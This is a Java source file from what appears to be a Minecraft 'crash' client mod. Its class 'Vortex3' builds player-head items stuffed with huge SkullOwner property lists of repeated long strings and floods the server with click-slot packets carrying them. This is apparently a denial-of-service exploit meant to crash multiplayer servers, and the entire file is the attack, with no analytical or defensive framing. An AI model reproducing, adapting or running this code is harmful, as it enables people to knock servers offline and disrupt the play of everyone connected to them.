package com.baosmp.baocrashv10.modules;
import it.unimi.dsi.fastutil.ints.Int2ObjectMaps;
import net.minecraft.item.ItemStack; import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound; import net.minecraft.nbt.NbtList; import net.minecraft.nbt.NbtString;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import net.minecraft.component.DataComponentTypes; import net.minecraft.component.type.NbtComponent;
import com.baosmp.baocrashv10.helpers.PacketHelper;
import java.util.UUID; import java.util.concurrent.ThreadLocalRandom;
public class Vortex3 {
    public static void send(int packets, int size, int length, String type) {
        NbtCompound skullTag = new NbtCompound(); NbtCompound skullOwner = new NbtCompound(); NbtCompound properties = new NbtCompound();
        if (type.equalsIgnoreCase("full")) {
            String boostString = "A".repeat(Math.min(length, 1024));
            NbtList propertyList = new NbtList();
            for (int a = 0; a < size; a++) {
                NbtCompound compound = new NbtCompound();
                compound.putString("Value", boostString); compound.putString("Signature", boostString);
                propertyList.add(compound);
            }
            properties.put("0", propertyList);
        } else {
            NbtList propertyList = new NbtList();
            for (int i = 0; i < size; i++) propertyList.add(new NbtCompound());
            properties.put("", propertyList);
        }
        skullOwner.put("Properties", properties);
        skullOwner.putString("Name", String.valueOf(ThreadLocalRandom.current().nextInt()));
        skullOwner.putString("Id", UUID.randomUUID().toString());
        skullTag.put("SkullOwner", skullOwner);
        ItemStack stack = new ItemStack(Items.PLAYER_HEAD);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(skullTag));
        for (int i = 0; i < packets; i++) PacketHelper.send(new ClickSlotC2SPacket(0, 0, 20, 0, SlotActionType.PICKUP_ALL, stack, Int2ObjectMaps.emptyMap()));
    }
}